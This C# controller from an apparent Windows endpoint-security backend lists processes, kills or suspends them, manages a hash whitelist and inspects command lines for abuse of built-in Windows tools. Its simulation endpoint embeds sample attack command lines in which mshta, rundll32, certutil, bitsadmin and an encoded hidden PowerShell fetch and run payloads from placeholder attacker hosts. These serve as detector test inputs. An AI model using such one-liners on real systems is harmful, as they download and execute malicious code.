using System.Diagnostics;
using Microsoft.AspNetCore.Mvc;
using Microsoft.EntityFrameworkCore;
using SysGuard.Backend.Data;
using SysGuard.Backend.Data.Entities;
using SysGuard.Backend.Services.Native;
using SysGuard.Backend.Services.WebSockets;

namespace SysGuard.Backend.Controllers;

[ApiController]
[Route("api/[controller]")]
public class ProcessesController : ControllerBase
{
    private readonly SysGuardDbContext _db;
    private readonly TelemetryWebSocketHub _wsHub;

    public ProcessesController(SysGuardDbContext db, TelemetryWebSocketHub wsHub)
    {
        _db = db;
        _wsHub = wsHub;
    }

    public class ProcessDto
    {
        public int Pid { get; set; }
        public int ParentPid { get; set; }
        public string Name { get; set; } = string.Empty;
        public string ExecutablePath { get; set; } = string.Empty;
        public string ElevationType { get; set; } = "Standard";
        public bool IsElevated { get; set; }
        public string Sha256 { get; set; } = string.Empty;
        public double WorkingSetMb { get; set; }
        public int ThreadCount { get; set; }
    }

    [HttpGet]
    public async Task<IActionResult> GetProcesses()
    {
        var parentMap = Win32ProcessApi.GetProcessParentMap();
        var whitelistedHashes = await _db.WhitelistedHashes
            .Select(w => w.Sha256Hash)
            .ToHashSetAsync(StringComparer.OrdinalIgnoreCase);

        var list = new List<ProcessDto>();
        var processes = Process.GetProcesses();

        foreach (var p in processes)
        {
            try
            {
                int pid = p.Id;
                parentMap.TryGetValue(pid, out int parentPid);

                string exePath = Win32ProcessApi.GetProcessExecutablePath(pid);
                string sha256 = Win32ProcessApi.GetFileSha256(exePath);
                bool isElevated = Win32ProcessApi.IsProcessElevated(pid, out string elevationType);

                list.Add(new ProcessDto
                {
                    Pid = pid,
                    ParentPid = parentPid,
                    Name = p.ProcessName,
                    ExecutablePath = exePath,
                    ElevationType = elevationType,
                    IsElevated = isElevated,
                    Sha256 = sha256,
                    WorkingSetMb = Math.Round(p.WorkingSet64 / (1024.0 * 1024.0), 2),
                    ThreadCount = p.Threads.Count
                });
            }
            catch
            {
                // Access denied or terminated during enumeration
            }
            finally
            {
                p.Dispose();
            }
        }

        return Ok(list.OrderBy(p => p.Name));
    }

    [HttpPost("{pid}/kill")]
    public IActionResult KillProcess(int pid)
    {
        string procName = string.Empty;
        string? exePath = null;
        DateTime? creationTime = null;
        try
        {
            using var p = System.Diagnostics.Process.GetProcessById(pid);
            procName = p.ProcessName;
            exePath = Win32ProcessApi.GetProcessExecutablePath(pid);
            creationTime = Win32ProcessApi.GetProcessCreationTimeUtc(pid);
        }
        catch { }

        bool success = Win32ProcessApi.SafeKillProcess(pid, procName, exePath, creationTime, out string resultMsg);
        if (success)
        {
            return Ok(new { success = true, message = resultMsg });
        }
        return BadRequest(new { success = false, message = resultMsg });
    }

    [HttpPost("{pid}/suspend")]
    public IActionResult SuspendProcess(int pid)
    {
        string procName = string.Empty;
        string? exePath = null;
        DateTime? creationTime = null;
        try
        {
            using var p = System.Diagnostics.Process.GetProcessById(pid);
            procName = p.ProcessName;
            exePath = Win32ProcessApi.GetProcessExecutablePath(pid);
            creationTime = Win32ProcessApi.GetProcessCreationTimeUtc(pid);
        }
        catch { }

        bool success = Win32ProcessApi.SafeSuspendProcess(pid, procName, exePath, creationTime, out string resultMsg);
        if (success)
        {
            return Ok(new { success = true, message = resultMsg });
        }
        return BadRequest(new { success = false, message = resultMsg });
    }

    [HttpPost("{pid}/resume")]
    public IActionResult ResumeProcess(int pid)
    {
        bool success = Win32ProcessApi.ResumeProcess(pid);
        if (success)
        {
            return Ok(new { success = true, message = $"Process {pid} resumed." });
        }
        return BadRequest(new { success = false, message = $"Failed to resume process {pid}." });
    }

    public record WhitelistRequest(string Sha256Hash, string ProcessName, string? Reason);

    [HttpPost("whitelist")]
    public async Task<IActionResult> AddToWhitelist([FromBody] WhitelistRequest req)
    {
        if (string.IsNullOrWhiteSpace(req.Sha256Hash))
        {
            return BadRequest(new { success = false, message = "SHA-256 hash is required" });
        }

        await Win32ProcessApi.AddHashToWhitelistAsync(_db, req.Sha256Hash, req.ProcessName, req.Reason);
        return Ok(new { success = true, message = $"SHA-256 {req.Sha256Hash} added to trusted whitelist." });
    }

    [HttpGet("whitelist")]
    public async Task<IActionResult> GetWhitelist()
    {
        var list = await _db.WhitelistedHashes.OrderByDescending(w => w.AddedAt).ToListAsync();
        return Ok(list);
    }

    [HttpDelete("whitelist/{hash}")]
    public async Task<IActionResult> RemoveFromWhitelist(string hash)
    {
        if (string.IsNullOrWhiteSpace(hash))
        {
            return BadRequest(new { success = false, message = "Hash is required" });
        }

        var normalized = hash.ToLowerInvariant();
        var existing = await _db.WhitelistedHashes.FindAsync(normalized);
        if (existing == null)
        {
            return NotFound(new { success = false, message = "Hash not found in whitelist." });
        }

        _db.WhitelistedHashes.Remove(existing);
        await _db.SaveChangesAsync();

        return Ok(new { success = true, message = $"SHA-256 {hash} removed from trusted whitelist." });
    }

    public record LolBinInspectRequest(string ProcessName, string? ExecutablePath, string CommandLine);

    [HttpPost("lolbin/inspect")]
    public IActionResult InspectCommandLine([FromBody] LolBinInspectRequest req)
    {
        if (string.IsNullOrWhiteSpace(req.ProcessName) || string.IsNullOrWhiteSpace(req.CommandLine))
        {
            return BadRequest(new { success = false, message = "ProcessName and CommandLine are required." });
        }

        var finding = LolBinInspector.Inspect(req.ProcessName, req.ExecutablePath ?? string.Empty, req.CommandLine);
        return Ok(new
        {
            detected = finding != null,
            finding
        });
    }

    [HttpPost("lolbin/test")]
    public async Task<IActionResult> SimulateLolBinAlert([FromQuery] string type = "POWERSHELL")
    {
        (string procName, string exePath, string cmdLine) = type.ToUpperInvariant() switch
        {
            "MSHTA" => (
                "mshta.exe",
                @"C:\Windows\System32\mshta.exe",
                "mshta.exe javascript:a=GetObject(\"script:https://malicious.example/payload.sct\").Exec();close()"
            ),
            "CERTUTIL" => (
                "certutil.exe",
                @"C:\Windows\System32\certutil.exe",
                @"certutil.exe -urlcache -split -f https://malicious.example/drop.exe C:\Users\Public\svchost.exe"
            ),
            "RUNDLL32" => (
                "rundll32.exe",
                @"C:\Windows\System32\rundll32.exe",
                @"rundll32.exe javascript:""\..\mshtml,RunHTMLApplication "";document.write();GetObject(""script:https://evil.example/a.sct"")"
            ),
            "BITSADMIN" => (
                "bitsadmin.exe",
                @"C:\Windows\System32\bitsadmin.exe",
                @"bitsadmin.exe /transfer sysupdate /download /priority high https://evil.example/agent.exe C:\Users\Public\agent.exe"
            ),
            _ => (
                "powershell.exe",
                @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                // Encodes "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')" in UTF-16LE Base64
                "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBwAC4AcABzADEAJwApAA=="
            )
        };

        var finding = LolBinInspector.Inspect(procName, exePath, cmdLine, "winword.exe");
        if (finding == null)
        {
            return BadRequest(new { success = false, message = "Simulation rule did not match." });
        }

        int dummyPid = 9412;
        await _wsHub.BroadcastAsync(new TelemetryMessage
        {
            Type = "THREAT_NEUTRALIZED",
            Timestamp = DateTime.UtcNow,
            Payload = new
            {
                pid = dummyPid,
                processName = procName,
                parentName = "winword.exe",
                commandLine = cmdLine,
                ruleId = finding.RuleId,
                technique = finding.Technique,
                confidence = finding.Confidence,
                decodedPayload = finding.DecodedPayload,
                action = "SIMULATED_ALERT",
                isSimulation = true,
                reason = $"[SIMULATION] {finding.Summary} [{finding.Technique}]",
                timestamp = DateTime.UtcNow
            }
        });

        try
        {
            _db.SecurityEvents.Add(new SecurityEventRecord
            {
                EventType = "LOLBIN_SIMULATED",
                Severity = finding.Severity,
                SourceModule = "LolBinInspectorTest",
                DetailsJson = System.Text.Json.JsonSerializer.Serialize(new
                {
                    finding.RuleId,
                    finding.Technique,
                    finding.Confidence,
                    finding.Summary,
                    finding.DecodedPayload,
                    isSimulation = true
                }),
                Timestamp = DateTime.UtcNow
            });
            await _db.SaveChangesAsync();
        }
        catch { }

        return Ok(new { success = true, simulated = true, finding });
    }
}

